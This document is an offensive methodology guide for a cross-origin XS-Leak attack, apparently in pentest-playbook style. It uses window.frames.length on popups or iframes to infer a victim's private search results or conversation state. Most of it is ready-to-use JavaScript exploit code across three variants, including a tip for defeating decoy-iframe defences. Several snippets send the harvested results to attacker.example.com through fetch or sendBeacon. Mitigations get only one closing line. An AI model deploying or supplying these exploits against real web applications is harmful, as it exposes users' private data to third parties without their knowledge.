# Cross-Origin iframe Count XS-Leak Oracle

## Overview

`window.frames.length` (= `window.length`) is readable cross-origin on any window/popup reference. Apps conditionally rendering different iframe counts based on authenticated state (search results, conversation presence, permission-gated components) → cross-origin oracle: open target URL in popup, read frame count → infer private state. Three variants: static count, popup location redirect for multi-query, temporal pattern analysis (dip detection).

---

## Indicators of Vulnerability

- Target endpoint is GET with no CSRF token
- Response page contains iframes whose count varies with authenticated user data
- Endpoint accessible via victim's session when opened cross-origin
- `window.open()` on target succeeds (no `Cross-Origin-Opener-Policy: same-origin`)
- iframe count (or temporal pattern) differs between at least two application states

---

## Variant 1: Static Frame Count Oracle

### Exploitation Methodology

Open target search/listing in popup, wait for load, read `popup.frames.length`. Application renders one iframe per result → count encodes result count. Craft boolean queries (0 results = false, 1+ = true).

**Boolean query patterns:**
- "items matching `[keyword]` in `[category]`" — 0 = absent, 1+ = present
- "users named `[name]` in my network" — 0 = no match, 1+ = match
- "posts by me containing `[text]`" — 0 = no post, 1+ = exists

### Example

```javascript
var popup = window.open(
  'https://search.target.example.com/search?q=keyword&filter=category'
);

setTimeout(function() {
  var frameCount = popup.frames.length; // cross-origin readable

  if (frameCount === 0) {
    report('not_found');
  } else {
    report('found', frameCount);
  }
}, 2000);
```

**Redirect same popup for next query:**

```javascript
// popup.location assignment is permitted cross-origin (unlike reading popup.document)
popup.location = 'https://search.target.example.com/search?q=next-keyword&filter=category';

setTimeout(function() {
  var nextCount = popup.frames.length;
  report('result_2', nextCount);
}, 2000);
```

**Full iteration loop:**

```javascript
var queries = [
  'https://search.target.example.com/search?q=term1',
  'https://search.target.example.com/search?q=term2',
  'https://search.target.example.com/search?q=term3',
];
var results = {};
var index = 0;
var popup = window.open(queries[index]);

function checkAndAdvance() {
  results[queries[index]] = popup.frames.length;
  index++;

  if (index < queries.length) {
    popup.location = queries[index];
    setTimeout(checkAndAdvance, 2000);
  } else {
    fetch('https://attacker.example.com/collect', {
      method: 'POST',
      body: JSON.stringify(results)
    });
    popup.close();
  }
}

setTimeout(checkAndAdvance, 2000);
```

---

## Variant 2: Popup Location Redirect for Multiple Queries

### Exploitation Methodology

After opening single popup with `window.open()`, redirect it with `popup.location = nextUrl` (cross-origin navigation assignment permitted). Avoids popup blockers (only one popup total); allows rapid iteration.

**Operational sequence:** single user interaction → capture popup reference → read frame count → redirect for next query → collect and exfiltrate.

### Example

```javascript
document.getElementById('play-button').addEventListener('click', function() {
  var popup = window.open(
    'https://search.target.example.com/search?q=first-term'
  );

  var queryQueue = [
    'https://search.target.example.com/search?q=second-term',
    'https://search.target.example.com/search?q=third-term',
  ];
  var collectedResults = [];
  var queueIndex = 0;

  var poller = setInterval(function() {
    var count = popup.frames.length;
    collectedResults.push({ frames: count });

    if (queueIndex < queryQueue.length) {
      popup.location = queryQueue[queueIndex];
      queueIndex++;
    } else {
      clearInterval(poller);
      sendResults(collectedResults);
    }
  }, 2500);
});

function sendResults(data) {
  navigator.sendBeacon(
    'https://attacker.example.com/xs-leak-results',
    JSON.stringify(data)
  );
}
```

**Tracking URL without cross-origin location read:**

```javascript
// popup.location.href throws cross-origin SecurityError — track independently
var queries = [
  { url: 'https://search.target.example.com/search?q=term-a', label: 'term-a' },
  { url: 'https://search.target.example.com/search?q=term-b', label: 'term-b' },
];
var currentIndex = 0;
var results = {};
var popup = window.open(queries[0].url);

function poll() {
  var frameCount = popup.frames.length;
  results[queries[currentIndex].label] = frameCount;
  currentIndex++;

  if (currentIndex < queries.length) {
    popup.location = queries[currentIndex].url;
    setTimeout(poll, 2500);
  } else {
    exfiltrate(results);
  }
}

setTimeout(poll, 2500);
```

---

## Variant 3: Temporal Frame Count Pattern Analysis

### Exploitation Methodology

Some apps render same final iframe count for multiple states, but loading sequence differs. Sample `window.frames.length` every 5–10ms; analyze time series for characteristic dip:

- **Empty/no-results state**: frame count rises to N, briefly dips, stabilizes (transient iframe torn down)
- **Full/has-results state**: frame count rises to N, stays stable

**Bypass note**: random "decoy" iframes may be defeated by detecting pattern shape not absolute count.

### Example

```javascript
var targetWin = window.open(
  'https://target.example.com/conversation?with=user123'
);

var timeSeries = [];
var SAMPLE_INTERVAL_MS = 10;
var OBSERVATION_WINDOW_MS = 2000;

var samplerInterval = setInterval(function() {
  timeSeries.push({
    t: Date.now(),
    n: targetWin.frames.length
  });
}, SAMPLE_INTERVAL_MS);

setTimeout(function() {
  clearInterval(samplerInterval);
  var state = detectState(timeSeries);
  reportState(state);
}, OBSERVATION_WINDOW_MS);

function detectState(series) {
  var peak = 0;
  var dipDetected = false;

  for (var i = 0; i < series.length; i++) {
    if (series[i].n > peak) {
      peak = series[i].n;
    }
    if (peak > 0 && series[i].n < peak) {
      dipDetected = true;
      break;
    }
  }

  // Dip = empty state; no dip = full state
  return dipDetected ? 'empty_state' : 'full_state';
}
```

**Via embedded iframe (if target allows framing):**

```javascript
var iframe = document.createElement('iframe');
iframe.src = 'https://target.example.com/app?state=check';
iframe.style.display = 'none';
document.body.appendChild(iframe);

var counts = [];
var interval = setInterval(function() {
  counts.push(iframe.contentWindow.length);
}, 10);

setTimeout(function() {
  clearInterval(interval);
  var peak = Math.max.apply(null, counts);
  var hasDropAfterPeak = counts.some(function(c, i) {
    return i > counts.indexOf(peak) && c < peak;
  });
  sendResults({ pattern: hasDropAfterPeak ? 'dip' : 'stable', counts: counts });
}, 2000);
```

---

## Validation and Impact Demonstration

### Confirm Oracle

```javascript
var knownPositive = window.open('https://search.target.example.com/search?q=known-existing-term');
setTimeout(function() {
  console.log('Positive state frame count:', knownPositive.frames.length);
  knownPositive.close();

  var knownNegative = window.open('https://search.target.example.com/search?q=zzz-nonexistent-xyz');
  setTimeout(function() {
    console.log('Negative state frame count:', knownNegative.frames.length);
    knownNegative.close();
    // Counts differ → oracle viable
  }, 2000);
}, 2000);
```

### Exploit — Static Count Oracle

```javascript
var sensitiveQueries = [
  { url: 'https://search.target.example.com/search?q=term1&filter=private-category', label: 'has_term1' },
  { url: 'https://search.target.example.com/search?q=term2&filter=private-category', label: 'has_term2' },
];
var findings = {};
var i = 0;
var popup = window.open(sensitiveQueries[0].url);

function step() {
  findings[sensitiveQueries[i].label] = (popup.frames.length > 0);
  i++;
  if (i < sensitiveQueries.length) {
    popup.location = sensitiveQueries[i].url;
    setTimeout(step, 2500);
  } else {
    popup.close();
    navigator.sendBeacon('https://attacker.example.com/results', JSON.stringify(findings));
  }
}
setTimeout(step, 2500);
```

### POC — Temporal Pattern (Variant 3)

```javascript
(function() {
  var popup = window.open('https://target.example.com/state-page?user=victim');
  var series = [];
  var start = Date.now();

  var id = setInterval(function() {
    series.push({ ms: Date.now() - start, frames: popup.frames.length });
    if (Date.now() - start > 3000) {
      clearInterval(id);
      popup.close();
      console.table(series);
      var peak = series.reduce(function(m, p) { return Math.max(m, p.frames); }, 0);
      var hasDip = series.some(function(p) { return p.frames < peak; });
      alert('Detected state: ' + (hasDip ? 'EMPTY (dip pattern)' : 'FULL (stable pattern)'));
    }
  }, 10);
})();
```

---

## Key Takeaways

- `window.frames.length` / `window.length` cross-origin readable by browser design; apps encoding state in iframe counts create oracle.
- Popup location redirect trick: `popup.location = newUrl` cross-origin allowed → many queries through one popup → avoids popup blocker re-prompts.
- Temporal pattern analysis extends attack when final frame count identical across states but loading sequence differs — detect load-and-teardown dip signatures.
- Mitigations: `Cross-Origin-Opener-Policy: same-origin` (severs popup reference); remove per-result iframes; randomize frame counts to not encode application state.
